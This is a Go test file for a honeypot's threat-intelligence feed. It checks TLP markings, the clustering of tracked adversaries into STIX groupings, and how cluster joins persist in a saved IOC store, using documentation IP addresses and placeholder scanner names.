// The feed is TLP:WHITE unless the operator says otherwise; clear is the same marking under its TLP 2.0 name.
func TestFeedTLPDefaultWhite(t *testing.T) {
	c, err := LoadIOCs("", nil)
	if err != nil {
		t.Fatal(err)
	}
	b := string(must(c.Bundle()))
	if !strings.Contains(b, "marking-definition--613f2e26-407d-48c7-9eca-b8e91df99dc9") || !strings.Contains(b, `"TLP:WHITE"`) {
		t.Fatalf("default marking is not TLP:WHITE: %.400s", b)
	}
	if err := c.SetTLP("CLEAR"); err != nil || c.TLP != "white" {
		t.Fatalf("clear: %v %q", err, c.TLP)
	}
	if c.SetTLP("purple") == nil {
		t.Fatal("an unknown TLP was accepted")
	}
}

// trackHostile is an adversary from ip that sends ua, past recon, as the feed sees it.
func trackHostile(tr *Tracker, ip, ua string) *Adversary {
	a, _ := tr.Resolve(nil, "ua:"+ua+"|"+ip)
	tr.See("ip", ip, "http", a.ID, ip, "", "")
	tr.See("ua", ua, "http", a.ID, ip, "", "")
	tr.Advance(a, 1)
	return a
}

// liveGroupingWith is the grouping not revoked whose refs hold ref, nil if none.
func liveGroupingWith(objs []map[string]any, ref string) map[string]any {
	for _, g := range feedGroupings(objs) {
		if g["revoked"] != true && slices.Contains(groupRefs(g), ref) {
			return g
		}
	}
	return nil
}

func TestFeedGroupsByCluster(t *testing.T) {
	docReportable(t)
	tr, _, clk := trackTracker(t)
	tr.IOC, _ = LoadIOCs("", nil)
	a := trackHostile(tr, "198.51.100.7", "EvilScanA/1.0")
	clk.add(time.Minute)
	b := trackHostile(tr, "203.0.113.9", "EvilScanB/2.0")
	objs := feedObjects(t, tr.IOC)
	uaA, uaB := indicatorFor(objs, "EvilScanA/1.0"), indicatorFor(objs, "EvilScanB/2.0")
	ga, gb := liveGroupingWith(objs, uaA), liveGroupingWith(objs, uaB)
	if uaA == "" || uaB == "" || ga == nil || gb == nil || ga["id"] == gb["id"] {
		t.Fatal("two adversaries apart should have a grouping each")
	}
	// b comes back from a's address with its cookie: the ip rule joins it to a's cluster, the older
	tr.BindToken(b, "tok-b-0123456789")
	tr.Resolve([]string{"tok-b-0123456789"}, "ua:EvilScanB/2.0|198.51.100.7")
	objs = feedObjects(t, tr.IOC)
	g := liveGroupingWith(objs, uaA)
	if g == nil || g["id"] != ga["id"] || !slices.Contains(groupRefs(g), uaB) || !strings.HasPrefix(g["description"].(string), "What a group of related adversaries") {
		t.Fatalf("the cluster's grouping %v", g)
	}
	n := 0
	for _, o := range objs {
		if o["id"] == gb["id"] {
			if n++; o["revoked"] != true {
				t.Fatalf("b's grouping is not revoked: %v", o)
			}
		}
	}
	if n != 1 || a.ID == b.ID {
		t.Fatalf("b's grouping went out %d times", n)
	}
}

func TestFeedSingletonGroupingUnchanged(t *testing.T) {
	docReportable(t)
	tr, _, _ := trackTracker(t)
	tr.IOC, _ = LoadIOCs("", nil)
	a := trackHostile(tr, "198.51.100.7", "EvilScanA/1.0")
	want := "grouping--" + fmtUUID(uuid5(tr.IOC.ns(), "grouping\x00"+a.ID))
	g := feedGroupings(feedObjects(t, tr.IOC))[want]
	if g == nil || g["description"] != "What one adversary La Brea tracked used: the addresses, clients and programs its sessions, cookies and credentials link." ||
		g["name"] != "Adversary "+want[len("grouping--"):][:8] {
		t.Fatalf("grouping %v", g)
	}
}

func TestFeedClusterFromStore(t *testing.T) {
	docReportable(t)
	dir := t.TempDir()
	path := filepath.Join(dir, "iocs.json")
	tr, _, clk := trackTracker(t)
	tr.IOC, _ = LoadIOCs(path, nil)
	a := trackHostile(tr, "198.51.100.7", "EvilScanA/1.0")
	clk.add(time.Minute)
	b := trackHostile(tr, "198.51.100.7", "EvilScanB/2.0")
	live := func(objs []map[string]any) map[string]string {
		out := map[string]string{}
		for id, g := range feedGroupings(objs) {
			if g["revoked"] != true {
				r := groupRefs(g)
				slices.Sort(r)
				out[id] = strings.Join(r, " ")
			}
		}
		return out
	}
	want := live(feedObjects(t, tr.IOC))
	if len(want) != 1 {
		t.Fatalf("groupings %v", want)
	}
	if err := tr.IOC.Save(); err != nil {
		t.Fatal(err)
	}
	// as a store saved between the join and the flatten holds it: the record has no cluster, the join does
	raw, _ := os.ReadFile(path)
	var f map[string]any
	if err := json.Unmarshal(raw, &f); err != nil {
		t.Fatal(err)
	}
	advs := f["adversaries"].(map[string]any)
	if advs[b.ID].(map[string]any)["cluster"] != a.ID {
		t.Fatalf("b's record %v", advs[b.ID])
	}
	delete(advs[b.ID].(map[string]any), "cluster")
	f["cluster_joins"] = map[string]string{b.ID: a.ID}
	raw, _ = json.Marshal(f)
	path2 := filepath.Join(dir, "iocs2.json")
	os.WriteFile(path2, raw, 0o600)
	c2, err := LoadIOCs(path2, nil) // -feed-export's path: no tracker
	if err != nil {
		t.Fatal(err)
	}
	if got := live(feedObjects(t, c2)); fmt.Sprint(got) != fmt.Sprint(want) {
		t.Fatalf("from the store %v, want %v", got, want)
	}
}

func TestIOCClusterJoinsFlattened(t *testing.T) {
	path := filepath.Join(t.TempDir(), "iocs.json")
	tr, _, clk := trackTracker(t)
	tr.IOC, _ = LoadIOCs(path, nil)
	x, _ := tr.Resolve(nil, "ua:x|198.51.100.7")
	tr.Advance(x, 1)
	clk.add(time.Minute)
	y, _ := tr.Resolve(nil, "ua:y|203.0.113.9")
	tr.Advance(y, 1)
	clk.add(time.Minute)
	z, _ := tr.Resolve(nil, "ua:z|203.0.113.9") // joins y by address
	tr.Advance(z, 1)
	tr.Signal(x, "tpl", "k", "")
	tr.Signal(y, "tpl", "k", "") // y's cluster joins x's
	if n := len(tr.IOC.clusterJoins); n != 2 {
		t.Fatalf("%d joins", n)
	}
	if err := tr.IOC.Save(); err != nil {
		t.Fatal(err)
	}
	raw, _ := os.ReadFile(path)
	var f struct {
		Adversaries  map[string]*advIOC `json:"adversaries"`
		ClusterJoins map[string]string  `json:"cluster_joins"`
	}
	if err := json.Unmarshal(raw, &f); err != nil {
		t.Fatal(err)
	}
	if len(f.ClusterJoins) != 0 || f.Adversaries[x.ID].Cluster != "" || f.Adversaries[y.ID].Cluster != x.ID || f.Adversaries[z.ID].Cluster != x.ID {
		t.Fatalf("joins %v, records x %q y %q z %q", f.ClusterJoins, f.Adversaries[x.ID].Cluster, f.Adversaries[y.ID].Cluster, f.Adversaries[z.ID].Cluster)
	}
}
